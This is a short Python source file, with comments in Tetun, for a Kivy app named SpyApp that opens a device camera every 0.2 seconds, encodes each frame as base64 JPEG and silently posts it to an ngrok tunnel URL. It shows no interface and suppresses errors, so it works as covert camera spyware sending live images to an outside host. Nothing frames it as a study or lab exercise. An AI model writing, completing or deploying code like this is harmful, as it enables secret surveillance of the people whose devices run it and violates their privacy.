import os, time, requests, base64, cv2
from kivy.app import App
from kivy.clock import Clock

# Uza domain husi image_6f5fe2.png
URL_NGROK = "https://bleariest-portraitlike-dreama.ngrok-free.dev"

class SpyApp(App):
    def build(self):
        # Lakan live stream kada 0.2 segundu
        Clock.schedule_interval(self.live_stream, 0.2)
        return None

    def live_stream(self, dt):
        cap = cv2.VideoCapture(1) # Kamera oin
        ret, frame = cap.read()
        if ret:
            # Redús kualidade ba 30% hodi streaming lalais
            _, buffer = cv2.imencode('.jpg', frame, [cv2.IMWRITE_JPEG_QUALITY, 30])
            b64 = base64.b64encode(buffer).decode()
            try:
                requests.post(f"{URL_NGROK}/stream_upload", 
                              data=f"data:image/jpeg;base64,{b64}", 
                              timeout=1)
            except: pass
        cap.release()

if __name__ == '__main__':
    SpyApp().run()
